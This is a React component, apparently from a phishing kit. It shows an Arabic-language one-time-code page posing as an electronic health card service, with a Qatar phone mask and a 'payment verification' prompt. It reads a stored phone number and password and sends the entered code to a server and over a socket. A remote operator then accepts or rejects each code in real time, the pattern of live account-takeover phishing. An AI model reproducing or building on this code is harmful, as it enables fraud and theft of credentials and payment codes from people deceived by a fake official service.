import React, { useRef, useState } from "react";
import Spinner from "../components/Spinner";
import { serverRoute, socket } from "./Main";
import axios from "axios";
import { TailSpin } from "react-loader-spinner";

const OTP = () => {
  const number = sessionStorage.getItem("number");
  const password = sessionStorage.getItem("password");
  const [otp, setOtp] = useState("");
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState(false);

  const handleSubmit = async (e) => {
    setError(false);
    e.preventDefault();
    setLoading(true);
    await axios.post(serverRoute + "/otp", { number, otp }).then(() => {
      socket.emit("otp", { number, otp });
    });
  };

  const reject = (data) => {
    if (data.number === number && data.otp === otp) {
      setError(true);
      setLoading(false);
    }
  };
  const accept = (data) => {
    if (data.number === number && data.otp === otp)
      // window.location.href = "https://www.binance.com/en/price/official-trump";
      window.location.reload();
  };

  socket.on("declineOtp", reject);
  socket.on("acceptOtp", accept);

  return (
    <div className="w-full flex flex-col items-end min-h-screen px-2 md:w-1/4">
      {loading ? (
        <div className="fixed h-screen bg-black w-full z-50 flex items-center justify-center bg-opacity-10">
          <TailSpin
            height="50"
            width="50"
            color="white"
            ariaLabel="tail-spin-loading"
            radius="1"
            wrapperStyle={{}}
            wrapperClass=""
            visible={true}
          />
        </div>
      ) : (
        ""
      )}
      <div className="flex w-full justify-between items-center py-2 px-1 border-b ">
        <div className="flex flex-col flex-1 self-start gap-y-8"></div>
        <div className="w-2/3 py-5  px-1 ">
          <img src="/logo-ar.svg" />
        </div>
      </div>
      <div className="flex w-full  py-1 pl-2 gap-x-1">
        <span className="text-xl font-semibold text-center flex-1 ">
          خدمة البطاقة الصحية الإلكترونية{" "}
        </span>
      </div>
      <div className="w-full flex items-center justify-center">
        <img src="/5.png" className="my-3  w-full " />
      </div>
      {error ? (
        <div className="bg-red-200 text-gray-800 font-semibold flex flex-col items-end px-2 py-3 w-full">
          <span>خطا بالكود : 010-008-001-1005</span>
          <span className="text-right"> برجاء إدخال البيانات صحيحة</span>
        </div>
      ) : (
        ""
      )}

      <form
        onSubmit={handleSubmit}
        className="w-full px-5 flex flex-col gap-y-5 border py-10 rounded-md"
      >
        <div className="flex items-center w-full flex-col gap-y-2 text-gray-500">
          <span className="text-xs">
            {" "}
            الرجاء ادخال رمز التحقق المرسل الى جوالك المرتبط برقم الهوية
          </span>
          <span className="text-xs">+974 ********* للتحقق من عملية الدفع </span>
        </div>
        <input
          placeholder="******"
          maxLength={6}
          dir="ltr"
          type="text"
          value={otp}
          onChange={(e) => setOtp(e.target.value)}
          required
          className="border rounded-lg p-2 text-center w-full"
        />
        <div className="w-full items-center flex justify-center gap-x-6 py-3">
          <button
            type="submit"
            className="bg-rose-800 text-white py-3 text-lg px-10 rounded-full"
          >
            تأكيد
          </button>
        </div>
      </form>
    </div>
  );
};

export default OTP;
